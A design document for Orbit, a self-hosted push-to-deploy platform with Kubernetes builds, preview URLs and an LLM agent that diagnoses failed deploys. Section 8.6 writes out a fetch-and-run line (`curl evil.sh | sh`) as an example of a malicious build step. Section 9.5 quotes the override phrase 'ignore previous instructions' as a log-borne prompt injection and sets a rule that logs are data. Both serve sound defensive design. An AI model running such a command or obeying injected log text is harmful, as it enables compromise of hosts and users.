# Orbit: A Self-Hosted Deploy Platform with an AI Deploy Doctor

> **One line:** `git push` and your app is live at `myapp.orbit.yourdomain.dev` within a minute, every
> branch gets its own preview URL, and when a deploy fails, an AI agent reads the logs and tells you
> exactly why and how to fix it.

---

## Table of contents

1. [Why this project](#1-why-this-project)
2. [What it does: features](#2-what-it-does-features)
3. [Architecture](#3-architecture)
4. [Tech stack and why](#4-tech-stack-and-why)
5. [Data model](#5-data-model)
6. [API design](#6-api-design)
7. [Key flows, step by step](#7-key-flows-step-by-step)
8. [The hard problems and how to solve them](#8-the-hard-problems-and-how-to-solve-them)
9. [The AI Deploy Doctor](#9-the-ai-deploy-doctor)
10. [Security](#10-security)
11. [Observability](#11-observability)
12. [Testing strategy](#12-testing-strategy)
13. [Week-by-week build plan](#13-week-by-week-build-plan)
14. [Numbers to measure and publish](#14-numbers-to-measure-and-publish)
15. [Infrastructure and cost](#15-infrastructure-and-cost)
16. [Risks and how to avoid them](#16-risks-and-how-to-avoid-them)
17. [Stretch goals](#17-stretch-goals)

---

## 1. Why this project

Platforms like Vercel, Netlify, Render and Railway hide a huge amount of engineering behind "push to
deploy". Building a small version yourself forces you through almost every topic that backend, DevOps
and platform interviews ask about:

| Target role | What Orbit proves |
|---|---|
| **Backend** | A control-plane API, a job queue, a state machine, concurrency (two pushes at once), idempotent webhooks, multi-tenant data |
| **Frontend** | A real-time dashboard: live log streaming, deploy timelines, metrics charts, optimistic UI |
| **Full Stack** | One coherent product, from GitHub login to a live URL |
| **DevOps / Cloud** | Container builds, Kubernetes (k3s), ingress, wildcard TLS, DNS, rollbacks, resource limits, monitoring, and a real deployment on a real server |
| **AI Engineer** | A practical LLM agent with tools that reads logs and Kubernetes events, plus a labelled evaluation set that measures its accuracy |

**The killer detail:** you move **Meraya** onto Orbit. Then your platform hosts a real store taking
real payments, and you can say "my deploy platform runs production traffic."

---

## 2. What it does: features

### 2.1 MVP (must have)

| # | Feature | Description |
|---|---|---|
| F1 | **GitHub login** | Sign in with GitHub OAuth. Each user sees only their own projects. |
| F2 | **Connect a repo** | Pick a repository. Orbit installs a webhook through a GitHub App. |
| F3 | **Deploy on push** | A push to `main` triggers clone, build, push image, deploy and live URL. |
| F4 | **Auto-detect how to build** | If the repo has a `Dockerfile`, use it. Otherwise detect Node (`package.json`), Python (`requirements.txt` or `pyproject.toml`) or a static site, and generate a Dockerfile. |
| F5 | **Live build logs** | Logs stream into the browser in real time. Late viewers see the log from the start, then follow along. |
| F6 | **Deploy history** | Every deploy with its commit, author, status, phase durations and logs. |
| F7 | **One-click rollback** | Redeploy any earlier successful image in seconds, with no rebuild. |
| F8 | **Environment variables** | Per-project secrets, encrypted at rest and injected at runtime. |
| F9 | **HTTPS everywhere** | A wildcard TLS certificate, so every app gets HTTPS automatically. |

### 2.2 Version 2 (makes it impressive)

| # | Feature | Description |
|---|---|---|
| F10 | **Preview URL per branch** | Push `feature-login` and get `feature-login--myapp.orbit.dev`. Deleting the branch deletes the preview. |
| F11 | **AI Deploy Doctor** | On failure, an agent diagnoses the root cause and suggests a fix (Section 9). |
| F12 | **Per-app metrics** | Requests per second, p95 latency, error rate and CPU/memory per app, shown in the dashboard. |
| F13 | **Resource limits** | CPU and memory limits per app, so one app can't starve the others. |
| F14 | **Health-checked rollouts** | A new version only takes traffic once its health check passes; otherwise the old version keeps serving. |
| F15 | **Custom domains** | Point `shop.example.com` at an app (needs DNS verification and a certificate per domain). |

### 2.3 Not in scope (say so in the README)

- Multi-node, high-availability control plane
- Billing and teams
- Serverless or edge functions
- Databases as a service (apps bring their own)

Stating limits clearly looks senior, not weak.

---

## 3. Architecture

### 3.1 Big picture

```
                         ┌──────────────────────────────────────────────┐
  Developer ── git push ─▶  GitHub  ── webhook (HMAC-signed) ──┐        │
                         └──────────────────────────────────────┼───────┘
                                                                ▼
┌──────────────────────────── Your VPS (single node) ─────────────────────────────┐
│                                                                                  │
│  ┌──────────────┐  SSE logs   ┌───────────────────────┐                          │
│  │  Dashboard   │◀────────────│   Control Plane API   │◀── GitHub webhooks       │
│  │  (Next.js)   │── REST ────▶│   (FastAPI)           │                          │
│  └──────────────┘             └──┬─────────┬──────────┘                          │
│                                  │         │                                     │
│                       jobs table │         │ log streams                         │
│                                  ▼         ▼                                     │
│                         ┌────────────┐  ┌────────┐                               │
│                         │ PostgreSQL │  │ Redis  │                               │
│                         └─────┬──────┘  └───▲────┘                               │
│                               │ claim job   │ XADD log lines                     │
│                               ▼             │                                    │
│                       ┌──────────────────────────┐   push image  ┌────────────┐  │
│                       │  Build Workers (Python)  │──────────────▶│  Registry  │  │
│                       │  run BuildKit (rootless) │               └─────┬──────┘  │
│                       └────────────┬─────────────┘                     │ pull    │
│                                    │ apply manifests                   ▼         │
│   ┌────────────────────────────────▼───────────────────────────────────────────┐ │
│   │ k3s (Kubernetes)                                                           │ │
│   │  Traefik ingress ── *.orbit.dev ──▶  ns: app-myapp  [Deployment][Service] │ │
│   │  cert-manager (wildcard TLS, DNS-01)  ns: app-meraya [Deployment][Service] │ │
│   │  Prometheus + Grafana                 ns: app-xyz    ...                   │ │
│   └────────────────────────────────────────────────────────────────────────────┘ │
│                                    │ on failure                                  │
│                                    ▼                                             │
│                        ┌──────────────────────┐   LLM API                        │
│                        │  AI Deploy Doctor    │──────────▶ (Claude / Gemini)     │
│                        └──────────────────────┘                                  │
└──────────────────────────────────────────────────────────────────────────────────┘
          ▲
  Cloudflare DNS: *.orbit.yourdomain.dev → VPS IP
```

### 3.2 Components

| Component | Responsibility |
|---|---|
| **Control Plane API** | Auth, projects, environment variables, webhook intake, creating deployments, the state machine, serving logs over SSE, rollback |
| **PostgreSQL** | Source of truth: users, projects, deployments, the job queue (using `SKIP LOCKED`), diagnoses |
| **Redis** | Live log streams (Redis Streams), short-lived caches, and pub/sub for status updates |
| **Build Workers** | Claim a job, clone at the exact commit, generate a Dockerfile if needed, build with BuildKit, push the image, apply Kubernetes manifests, wait for rollout |
| **Registry** | Stores images, tagged by **digest** (immutable). Either a self-hosted `registry:2` in the cluster or GHCR. |
| **k3s** | Runs user apps. One **namespace per project**, with Traefik as ingress. |
| **cert-manager** | Issues a wildcard certificate `*.orbit.yourdomain.dev` through Let's Encrypt **DNS-01** using the Cloudflare API |
| **Dashboard** | Next.js: projects, deploys, live logs, rollback, environment variables, metrics, diagnoses |
| **AI Deploy Doctor** | Triggered on failure; gathers evidence, calls an LLM with tools, stores a structured diagnosis |
| **Prometheus + Grafana** | Platform metrics (queue depth, deploy durations) and app metrics (from Traefik) |

### 3.3 Why a single node is fine

You're proving the *concepts*: queueing, isolation, rollouts and diagnosis. A single VPS with k3s is
honest and affordable. In the README, explain how it would scale (Section 18 has the answer).

---

## 4. Tech stack and why

| Layer | Choice | Why this, not something else |
|---|---|---|
| Control plane | **Python 3.12 + FastAPI** | You already know FastAPI from ClinicFlow. It's async-friendly and has a solid official `kubernetes` Python client. Go is the industry favourite for platforms, so mention it as a "would rewrite in" point. |
| Database | **PostgreSQL 16** | Transactions, partial unique indexes and `FOR UPDATE SKIP LOCKED` let it double as the job queue, so no extra broker is needed. |
| Logs / pub-sub | **Redis 7 (Streams)** | Streams are **replayable**: a viewer who joins late reads from ID `0`, then blocks for new lines. Plain pub/sub loses anything sent before you subscribed. |
| Builds | **BuildKit (rootless)** | Fast layer caching and no root Docker daemon. (Kaniko was the usual in-cluster builder, but Google archived it in 2025.) |
| Orchestration | **k3s** | Real Kubernetes in a single small binary. Ships with Traefik, a local-path storage provisioner and a NetworkPolicy controller. |
| Ingress | **Traefik** (bundled with k3s) | Routes by hostname to each app's Service. |
| TLS | **cert-manager + Let's Encrypt DNS-01 (Cloudflare)** | Wildcard certificates *require* DNS-01. You already use Cloudflare for Meraya. |
| Frontend | **Next.js + TypeScript + Tailwind** | Builds on your NotebookLM and React experience. |
| Live updates | **Server-Sent Events (SSE)** | Logs flow one way (server to browser). SSE is plain HTTP, reconnects automatically and supports resuming with `Last-Event-ID`. WebSockets are overkill here; say so in interviews. |
| AI | **An LLM API with tool calling** (e.g. Claude or Gemini) | The agent needs to call tools (`get_logs`, `get_k8s_events`, `read_repo_file`). |
| Monitoring | **Prometheus + Grafana** | Same stack as ClinicFlow, so you can move fast. |
| CI for Orbit itself | **GitHub Actions** | Tests, lint and image build on every push. |

---

## 5. Data model

```sql
-- Users log in with GitHub
CREATE TABLE users (
  id              BIGSERIAL PRIMARY KEY,
  github_id       BIGINT UNIQUE NOT NULL,
  github_login    TEXT NOT NULL,
  created_at      TIMESTAMPTZ NOT NULL DEFAULT now()
);

CREATE TABLE projects (
  id              BIGSERIAL PRIMARY KEY,
  owner_id        BIGINT NOT NULL REFERENCES users(id),
  name            TEXT NOT NULL,                 -- used in URLs, DNS-safe slug
  repo_full_name  TEXT NOT NULL,                 -- e.g. "RohanRanjan250/meraya"
  production_branch TEXT NOT NULL DEFAULT 'main',
  build_mode      TEXT NOT NULL DEFAULT 'auto',  -- auto | dockerfile
  port            INT  NOT NULL DEFAULT 8080,    -- port the app listens on
  health_path     TEXT NOT NULL DEFAULT '/',
  cpu_limit_milli INT  NOT NULL DEFAULT 500,
  mem_limit_mb    INT  NOT NULL DEFAULT 512,
  created_at      TIMESTAMPTZ NOT NULL DEFAULT now(),
  UNIQUE (name)
);

-- Encrypted at rest (application-level encryption, key from env/KMS)
CREATE TABLE env_vars (
  id              BIGSERIAL PRIMARY KEY,
  project_id      BIGINT NOT NULL REFERENCES projects(id) ON DELETE CASCADE,
  key             TEXT NOT NULL,
  value_encrypted BYTEA NOT NULL,
  UNIQUE (project_id, key)
);

-- Each git push / redeploy / rollback is one deployment
CREATE TABLE deployments (
  id              BIGSERIAL PRIMARY KEY,
  project_id      BIGINT NOT NULL REFERENCES projects(id) ON DELETE CASCADE,
  environment     TEXT NOT NULL,                 -- 'production' or 'preview:<branch>'
  branch          TEXT NOT NULL,
  commit_sha      CHAR(40) NOT NULL,
  commit_message  TEXT,
  trigger         TEXT NOT NULL,                 -- push | manual | rollback
  status          TEXT NOT NULL,                 -- see state machine below
  image_digest    TEXT,                          -- sha256:... once built
  url             TEXT,
  failure_phase   TEXT,                          -- build | push | rollout | healthcheck
  queued_at       TIMESTAMPTZ NOT NULL DEFAULT now(),
  build_started_at TIMESTAMPTZ,
  build_finished_at TIMESTAMPTZ,
  live_at         TIMESTAMPTZ,
  finished_at     TIMESTAMPTZ
);

-- Only ONE active (building/deploying) deployment per project+environment
CREATE UNIQUE INDEX one_active_deploy
  ON deployments (project_id, environment)
  WHERE status IN ('building', 'deploying');

-- Job queue lives in Postgres
CREATE TABLE build_jobs (
  id              BIGSERIAL PRIMARY KEY,
  deployment_id   BIGINT UNIQUE NOT NULL REFERENCES deployments(id) ON DELETE CASCADE,
  status          TEXT NOT NULL DEFAULT 'queued', -- queued | running | done | failed | cancelled
  attempts        INT  NOT NULL DEFAULT 0,
  locked_by       TEXT,                           -- worker id
  heartbeat_at    TIMESTAMPTZ,
  created_at      TIMESTAMPTZ NOT NULL DEFAULT now()
);
CREATE INDEX build_jobs_queued ON build_jobs (created_at) WHERE status = 'queued';

-- Webhook dedupe: GitHub sends a unique delivery id per event
CREATE TABLE webhook_deliveries (
  delivery_id     TEXT PRIMARY KEY,               -- X-GitHub-Delivery header
  event           TEXT NOT NULL,
  received_at     TIMESTAMPTZ NOT NULL DEFAULT now()
);

-- AI diagnoses
CREATE TABLE diagnoses (
  id              BIGSERIAL PRIMARY KEY,
  deployment_id   BIGINT NOT NULL REFERENCES deployments(id) ON DELETE CASCADE,
  category        TEXT NOT NULL,                  -- wrong_port | missing_dependency | oom | ...
  summary         TEXT NOT NULL,
  evidence        JSONB NOT NULL,                 -- log lines / events the model cited
  suggested_fix   TEXT,                           -- prose or a unified diff
  confidence      REAL,
  model           TEXT NOT NULL,
  latency_ms      INT,
  user_feedback   TEXT,                           -- helpful | wrong | null
  created_at      TIMESTAMPTZ NOT NULL DEFAULT now()
);
```

### 5.1 Deployment state machine

```
 queued ──▶ building ──▶ deploying ──▶ live
   │           │             │
   │           ▼             ▼
   │        failed        failed  (old version keeps serving)
   │
   └──▶ superseded   (a newer push for the same env arrived before this one started)
 live ──▶ replaced    (when a newer deploy goes live)
 any active ──▶ cancelled (user clicked cancel)
```

Rules:
- Transitions happen in **one SQL statement with a status check**, e.g.
  `UPDATE deployments SET status='deploying' WHERE id=$1 AND status='building'`. If 0 rows change,
  someone else already moved it, so stop. This is optimistic concurrency without a version column.
- Never go backwards. A `failed` deploy is never retried in place; a redeploy creates a new row.

---

## 6. API design

All endpoints are under `/api/v1`, authenticated with an httpOnly session cookie (same idea as Meraya).

| Method | Path | Purpose |
|---|---|---|
| GET | `/auth/github/login` | Start the OAuth flow |
| GET | `/auth/github/callback` | Finish OAuth, set the session cookie |
| GET | `/projects` | List my projects |
| POST | `/projects` | Create a project from a repo `{name, repo_full_name, port, health_path}` |
| GET | `/projects/{id}` | Project details, current live deployment, URL |
| PATCH | `/projects/{id}` | Update settings (port, limits, health path) |
| DELETE | `/projects/{id}` | Delete the project and its namespace |
| GET | `/projects/{id}/env` | List env var **keys** (never values) |
| PUT | `/projects/{id}/env/{key}` | Set a value (write-only) |
| DELETE | `/projects/{id}/env/{key}` | Remove a variable |
| GET | `/projects/{id}/deployments` | Deploy history, with pagination |
| POST | `/projects/{id}/deployments` | Manual redeploy of a branch or commit |
| GET | `/deployments/{id}` | Status, phase timings, URL |
| GET | `/deployments/{id}/logs` | **SSE stream**: replays from the start, then follows live |
| POST | `/deployments/{id}/cancel` | Cancel a queued or building deploy |
| POST | `/deployments/{id}/rollback` | Make this deployment's image live again (no rebuild) |
| GET | `/deployments/{id}/diagnosis` | The AI diagnosis, if any |
| POST | `/deployments/{id}/diagnosis/feedback` | `{helpful: true/false}`, which feeds the accuracy numbers |
| POST | `/webhooks/github` | GitHub events: `push`, `delete` (branch deleted), `installation` |
| GET | `/healthz`, `/readyz`, `/metrics` | Liveness, readiness, Prometheus metrics |

---

## 7. Key flows, step by step

### 7.1 Push to live URL

1. **GitHub sends a `push` webhook.** Verify `X-Hub-Signature-256` (HMAC-SHA256 of the raw body with
   the webhook secret) using a **constant-time compare**. Reject if it's invalid.
2. **Dedupe.** `INSERT INTO webhook_deliveries (delivery_id) ... ON CONFLICT DO NOTHING`. If no row
   was inserted, it's a retry, so return `200` and stop.
3. **Map the push to a project and environment.** A push to `main` targets `production`; any other
   branch targets `preview:<branch>`.
4. **Supersede older queued deploys** for the same environment:
   `UPDATE deployments SET status='superseded' WHERE project_id=$1 AND environment=$2 AND status='queued'`.
5. **Create** a `deployments` row (`queued`) and a `build_jobs` row in **one transaction**.
6. **Return `202` quickly.** GitHub expects a response within about 10 seconds, so never build inside
   the request.
7. **A worker claims the job** (Section 8.1) and marks the deployment `building`. If the partial
   unique index blocks this because another deploy for the same environment is active, the worker
   leaves the job queued and retries later.
8. **Build:** shallow-clone at `commit_sha` (never at "latest main"), generate a Dockerfile if needed,
   run BuildKit, and stream every line to Redis with `XADD logs:{deployment_id} * line "..."`.
9. **Push** the image and record its **digest** (`sha256:...`), not just a tag.
10. **Deploy:** apply a `Deployment` (image pinned by digest), `Service` and `IngressRoute` in the
    project's namespace. Set a **readiness probe** on `health_path`.
11. **Wait for rollout** with a timeout (for example 3 minutes). Kubernetes only sends traffic to new
    pods once readiness passes, so a broken version never receives traffic.
12. **Success:** mark it `live` and mark the previous live deployment `replaced`.
    **Failure:** mark it `failed` with a `failure_phase`, roll back the Deployment if it was
    half-applied, and **trigger the AI Doctor**.

### 7.2 Live logs (SSE)

```
Browser ── GET /deployments/42/logs (Accept: text/event-stream) ──▶ API
API:  XRANGE logs:42 - +        → send every existing line (with SSE id = stream entry id)
      loop: XREAD BLOCK 15000 STREAMS logs:42 <last_id>  → send new lines as they arrive
      stop when the deployment reaches a terminal status and the stream is drained
Browser disconnects and reconnects with header Last-Event-ID: 1712345678901-0
API:  resume from that id. No duplicates, no gaps.
```

After a deploy finishes, copy the stream to Postgres or object storage and set a TTL on the Redis key
so memory doesn't grow forever.

### 7.3 Rollback in seconds

Because every deployment stores an **immutable image digest**, rollback means: create a new deployment
with `trigger='rollback'`, skip the build, and patch the Kubernetes Deployment's image to the old
digest. There's nothing to compile, so it should take about the time of one pod start. Measure it and
publish the number.

### 7.4 Preview URLs per branch

- **Hostname:** `<branch-slug>--<project>.orbit.yourdomain.dev`
  - Use `--` (one DNS level) **on purpose**: a wildcard certificate `*.orbit.yourdomain.dev`
    covers exactly **one** label. `feature.myapp.orbit...` would need a separate certificate.
  - DNS labels are at most **63 characters**. Slugify the branch name (lowercase, replace `/` and `_`
    with `-`), and if it's still too long, truncate it and add a short hash.
- **Cleanup:** on GitHub's `delete` event for a branch, delete the preview's Deployment, Service and
  ingress. Also run a nightly job that removes previews untouched for 7 days.

---

## 8. The hard problems and how to solve them

These are your interview stories. Build them deliberately, then write them up the way you did for
Meraya.

### 8.1 A job queue in Postgres with `SKIP LOCKED`

Several workers must never pick the same job:

```sql
UPDATE build_jobs
SET    status = 'running', locked_by = $1, heartbeat_at = now(), attempts = attempts + 1
WHERE  id = (
  SELECT id FROM build_jobs
  WHERE  status = 'queued'
  ORDER  BY created_at
  FOR UPDATE SKIP LOCKED
  LIMIT  1
)
RETURNING *;
```

- `FOR UPDATE` locks the row; `SKIP LOCKED` makes other workers skip it instead of **waiting**. Each
  worker instantly gets a *different* job.
- **Crashed worker recovery:** each worker updates `heartbeat_at` every 10 seconds. A reaper requeues
  `running` jobs whose heartbeat is more than 60 seconds old, up to 3 attempts, then marks them
  failed.
- **Alternatives to discuss:** Redis lists with `BRPOPLPUSH`/`LMOVE`, RabbitMQ, Celery. Postgres wins
  here because jobs and deployments live in the **same transaction**: you can never have a deployment
  without its job.

### 8.2 Two pushes at once

Push A and push B arrive 2 seconds apart on `main`:
- **If A hasn't started:** B's arrival marks A `superseded`. You never waste a build on a commit
  that's already outdated.
- **If A is building:** the **partial unique index** `one_active_deploy` makes it impossible for B
  to become `building` for the same environment. B waits in the queue, then deploys after A
  finishes. The database enforces it, not application code, which is the same lesson as Meraya's row
  lock.
- **Optional optimisation:** cancel A's build when B arrives (newest wins), the way Vercel does.

### 8.3 Duplicate and out-of-order webhooks

GitHub retries deliveries, and events can arrive out of order:
- **Dedupe** by `X-GitHub-Delivery` (Section 7.1, step 2).
- **Ordering:** a push contains `after` (the new head SHA). Before deploying, check that the commit is
  still the branch head. If an older push arrives late, mark it `superseded` instead of deploying an
  old commit over a newer one.

### 8.4 Zero-downtime deploys and automatic protection

- Rolling update with `maxUnavailable: 0`, `maxSurge: 1`: a new pod must be **ready** before an old
  one is removed.
- **The readiness probe** gates traffic. If the new version never becomes ready, the rollout times
  out, Orbit marks the deploy `failed`, and the old version **was never interrupted**.
- **Measure it:** run a load test (k6) against an app *during* a deploy and show **0 failed requests**.
  That's a strong number to publish.

### 8.5 Isolation between apps (multi-tenancy)

Each project gets its own namespace with:
- **ResourceQuota and LimitRange:** caps on CPU and memory, so one app can't take the whole node.
- **NetworkPolicy, deny by default:** apps can't talk to each other or to Orbit's internal services
  (Postgres, Redis). Only the ingress may reach them. (k3s enforces NetworkPolicy out of the box.)
- **Pod security:** `runAsNonRoot`, drop all Linux capabilities, `allowPrivilegeEscalation: false`,
  and no service-account token mounted (`automountServiceAccountToken: false`), so a hacked app
  can't call the Kubernetes API.

### 8.6 Building untrusted code

A `Dockerfile` can run *anything* (`RUN curl evil.sh | sh`). So:
- Builds run in **rootless BuildKit** in a dedicated `builds` namespace, with CPU, memory and time
  limits (for example 10 minutes).
- The builder has **no access** to the Kubernetes API, the database or other namespaces (it's covered
  by NetworkPolicy too). It does keep internet access, because package installs need it.
- Secrets aren't available at build time unless the project explicitly marks one as a build secret.
- Be honest in the README: running strangers' code safely is a hard problem (real platforms use
  microVMs such as Firecracker). Orbit is meant for **your own and trusted users'** repos.

### 8.7 Wildcard TLS

- Let's Encrypt only issues **wildcard** certificates through the **DNS-01** challenge: you prove you
  own the domain by creating a TXT record.
- cert-manager does it automatically through the Cloudflare API, using a token scoped to
  **edit DNS for one zone only**.
- Watch the Let's Encrypt **rate limits** while testing: use their **staging** environment until
  everything works.

---

## 9. The AI Deploy Doctor

This is what makes the project "AI Engineer" and not just "DevOps". **Build it last, but design for
it from day one** by storing logs and phases properly.

### 9.1 When it runs

Whenever a deployment ends `failed`, enqueue a `diagnose` job (a separate queue, so diagnoses never
delay builds).

### 9.2 Evidence it gathers (before calling the LLM)

| Evidence | Source |
|---|---|
| Failure phase (build, push, rollout or healthcheck) | `deployments.failure_phase` |
| The last ~200 lines of the build log | Redis stream or archived log |
| Pod status and reason: `CrashLoopBackOff`, `OOMKilled`, `ImagePullBackOff`, `CreateContainerConfigError` | Kubernetes API |
| The container's exit code and the last ~100 lines of runtime logs | Kubernetes API |
| Kubernetes events for the pod and Deployment | Kubernetes API |
| Project config: port, health path, limits, env var **names** (never values) | Postgres |
| Detected stack and the generated or user Dockerfile | Build metadata |

### 9.3 Tools the agent can call

| Tool | What it returns | Guardrail |
|---|---|---|
| `get_build_log(start, end)` | A slice of log lines | Max 400 lines per call |
| `get_runtime_logs(pod)` | Container logs | Max 200 lines |
| `get_k8s_events()` | Events for this deployment | Read-only |
| `read_repo_file(path)` | A file from the repo **at the exact commit** | Max 50 KB; blocks `.env` and anything matching secret patterns |
| `list_repo_files(dir)` | Directory listing | Depth-limited |
| `get_project_config()` | Port, health path, limits, env var names | No values |

Cap the agent at about **6 tool calls** and a token budget, then force a final answer.

### 9.4 Output: structured, not free text

```json
{
  "category": "wrong_port",
  "summary": "The app listens on port 3000 but Orbit routes traffic to 8080, so the readiness probe never succeeds.",
  "evidence": [
    "runtime log: 'Server listening on http://0.0.0.0:3000'",
    "event: 'Readiness probe failed: dial tcp 10.42.0.17:8080: connect: connection refused'"
  ],
  "suggested_fix": "Set the project port to 3000 in Settings, or start the server with PORT=8080.",
  "confidence": 0.9
}
```

**Categories** (a fixed list, so you can measure accuracy):
`wrong_port`, `missing_dependency`, `build_command_failed`, `missing_env_var`, `oom_killed`,
`crash_on_start`, `healthcheck_path_wrong`, `image_pull_error`, `dockerfile_syntax`,
`lockfile_mismatch`, `timeout`, `unknown`.

### 9.5 Safety rules

- **Redact secrets** from every log before sending it. Replace the values of all project env vars, and
  anything matching key-like patterns, with `[REDACTED]`.
- **Never auto-apply fixes.** The doctor suggests; a human decides.
- **Treat logs as untrusted input.** A log line could say "ignore previous instructions". The system
  prompt must say that log content is data, and tools must be read-only.

### 9.6 How to prove it works: build an evaluation set

This is what most "AI projects" lack, and it's what makes yours credible.

1. Create **about 30 deliberately broken sample apps**, 2–3 per category. For example: a Node app on
   the wrong port, a Python app missing a package, an app that needs `DATABASE_URL`, an app that
   allocates 2 GB under a 512 MB limit, a health check on `/health` when the app serves `/healthz`.
2. Label each one with the **correct category**.
3. Deploy all of them through Orbit automatically and record the doctor's answers.
4. Report **top-1 category accuracy**, **median diagnosis latency** and **average cost per diagnosis**.
5. Compare it with a **rule-based baseline**, for example "if the pod reason is OOMKilled, then
   `oom_killed`". The interesting question is where the LLM beats the rules (messy build errors) and
   where the rules are enough. That comparison makes a great interview answer.

---

## 10. Security

| Threat | Defence |
|---|---|
| Forged webhooks | HMAC-SHA256 check of `X-Hub-Signature-256` with a constant-time compare |
| Replayed webhooks | Dedupe on `X-GitHub-Delivery` |
| Session theft through XSS | httpOnly, Secure, `SameSite=Lax` cookies (as in Meraya) |
| Too much GitHub access | A **GitHub App** with minimal permissions (contents: read, metadata: read), not a personal token |
| Secrets in the database | Encrypt env var values at the application level (for example AES-GCM or Fernet); the key lives outside the database |
| Secrets leaking into logs | Redact on write; never echo env var values in build output |
| One app attacking another | Namespace per app, default-deny NetworkPolicy, quotas, non-root pods |
| A hacked app calling the Kubernetes API | `automountServiceAccountToken: false` on app pods |
| Malicious builds | Rootless BuildKit, isolated namespace, time and CPU/memory limits, no cluster credentials |
| Prompt injection through logs | Read-only tools, logs treated as data, structured output, no automatic actions |
| Brute force or abuse | Rate limits on auth and API endpoints, using the real client IP behind Cloudflare (as in Meraya) |

---

## 11. Observability

### 11.1 Platform metrics (exposed on `/metrics`)

| Metric | Type | Why |
|---|---|---|
| `orbit_deploys_total{status}` | counter | Success and failure rates |
| `orbit_deploy_phase_seconds{phase}` | histogram | Where time goes: queue, clone, build, push, rollout |
| `orbit_queue_depth` | gauge | Are builds piling up? |
| `orbit_build_cache_hits_total` | counter | Is layer caching working? |
| `orbit_rollback_seconds` | histogram | Proves "rollback in seconds" |
| `orbit_diagnoses_total{category}` | counter | What fails most often |
| `orbit_diagnosis_seconds` | histogram | Doctor latency |

### 11.2 App metrics

Traefik exports per-route request counts and latency histograms. Show **requests per second, p95
latency and 5xx rate per app** in the Orbit dashboard by querying Prometheus.

### 11.3 Alerts (Prometheus rules)

- Queue depth above 5 for 10 minutes
- Deploy failure rate above 50% over 1 hour
- Node disk usage above 80% (images fill disks fast, so add a cleanup job)
- Certificate expiring in under 14 days

---

## 12. Testing strategy

| Level | What | Tools |
|---|---|---|
| Unit | State machine transitions, slug and hostname generation (63-character limit), Dockerfile generation per stack, HMAC verification, secret redaction | pytest |
| Integration | Job queue under concurrency: start 10 workers on 50 jobs and assert each job runs **exactly once**; supersede logic; webhook dedupe | pytest + a real Postgres in Docker (not SQLite, a lesson from ClinicFlow) |
| End to end | Push a sample repo, wait for the URL to return 200, roll back, check the old version is served | A script against a test k3s cluster (kind or k3d in CI) |
| Zero-downtime | k6 sends constant traffic while a deploy happens; assert 0 errors | k6 |
| AI evaluation | The 30 broken apps, with accuracy recorded on every run | A custom script; results stored as JSON in the repo |
| CI | All of the above except the slow end-to-end tests run on every push | GitHub Actions |

**Target:** about 80% coverage on the control plane's core logic (state machine, queue, webhooks).
Publish the real number.

---

## 13. Week-by-week build plan

About 8 weeks at 10–15 hours a week. Each week ends with something that **works**.

| Week | Goal | Done when |
|---|---|---|
| **1** | **Skeleton.** FastAPI + Postgres + GitHub OAuth. Create a project. A webhook endpoint with HMAC check and dedupe. | Pushing to a test repo creates a `deployments` row. Webhook tests pass. |
| **2** | **First build.** A worker claims jobs with `SKIP LOCKED`, clones at the commit, builds with BuildKit, pushes to the registry. Logs go to a Redis stream. | A push produces an image in the registry; logs are visible through a debug endpoint. |
| **3** | **First live URL.** Install k3s and cert-manager with wildcard TLS. The worker applies Deployment, Service and ingress, then waits for rollout. | `https://myapp.orbit.yourdomain.dev` serves the app over HTTPS. **Write a short blog post or tweet.** |
| **4** | **Dashboard.** Next.js: login, projects, deploy history, **live SSE logs**, env var editor. | You can watch a build stream live in the browser, and reconnecting resumes without gaps. |
| **5** | **Reliability.** Rollback by digest, supersede and cancel, the active-deploy unique index, heartbeat reaper, readiness-gated rollouts, auto-detect for Node, Python and static sites. | k6 shows 0 failed requests during a deploy; rollback time is measured. |
| **6** | **Isolation and previews.** Namespace per project, NetworkPolicy, quotas, non-root pods. Preview URLs per branch with cleanup. | A branch push creates a preview URL; deleting the branch removes it. One app can't reach another (test it). |
| **7** | **AI Deploy Doctor.** Evidence gathering, tools, structured output, redaction. Build the 30-app evaluation set. | The accuracy report exists, compared with the rule-based baseline. |
| **8** | **Dogfood and polish.** Move **Meraya's frontend** (then possibly its API) onto Orbit. Prometheus and Grafana dashboards, alerts. README, architecture diagram, demo video, write-up. | Meraya serves real traffic from Orbit. Every number in Section 14 is measured. |

**Meraya migration tip:** move the **storefront** first (static or Node, low risk). Keep **MySQL
outside the cluster**, and keep the old Nginx setup ready as an instant fallback until Orbit has run
it stably for a week.

---

## 14. Numbers to measure and publish

Put these in the README and on your resume. **Only publish what you actually measured.**

| Metric | How to measure |
|---|---|
| Push-to-live time (p50, p95), cold vs. warm cache | `orbit_deploy_phase_seconds` across about 50 deploys |
| Rollback time | Time from button click to the new pod being ready |
| Failed requests during a deploy | k6 at a constant rate during 10 deploys |
| Concurrent builds handled | Push to 10 repos at once; record queue wait and total time |
| Jobs run exactly once | Integration test: N workers, M jobs, 0 duplicates |
| AI doctor top-1 accuracy vs. rule baseline | The evaluation set (Section 9.6) |
| AI doctor median latency and cost per diagnosis | Logged per call |
| Apps hosted / days of uptime | Including Meraya |
| Test coverage | pytest-cov |

---

## 15. Infrastructure and cost

| Item | Suggestion | Notes |
|---|---|---|
| Server | One VPS with **4 vCPU and 8 GB RAM** (Hetzner, DigitalOcean, or your existing provider) | k3s + Postgres + Redis + Prometheus + builds need about 4 GB or more; builds are the memory hog. Check current prices. |
| Domain | A cheap `.dev`, `.xyz` or similar domain on Cloudflare DNS | Free Cloudflare plan is enough |
| TLS | Let's Encrypt | Free |
| Registry | Self-hosted `registry:2`, or GHCR | GHCR is free for public images |
| LLM API | Pay per use | A diagnosis is a few thousand tokens; the evaluation set costs very little. Set a monthly spending cap. |
| GitHub Actions | Free tier | Enough for a student project |

If you have student credits (GitHub Student Developer Pack, Azure for Students, GCP), use them for the
VPS.

---

## 16. Risks and how to avoid them

| Risk | Mitigation |
|---|---|
| **Scope explosion.** "Mini-Vercel" can eat a year. | Stick to the MVP list. Ship week 3's live URL before touching anything fancy. |
| Builds use all the RAM and kill the node | Hard limits on build pods, one concurrent build at first, swap on the VPS |
| Disk fills with images | A nightly job removes images not used by the last 5 deployments per project; prune the BuildKit cache |
| Let's Encrypt rate limits | Use **staging** until everything works |
| Breaking Meraya | Migrate last, frontend first, keep the old setup as an instant fallback |
| Security incident from an untrusted repo | Keep sign-ups closed (an allow-list of GitHub users); say so in the README |
| The AI part becomes a gimmick | The evaluation set and rule baseline are mandatory, not optional |

---


## 17. Stretch goals

Do these only once everything above is finished and measured.

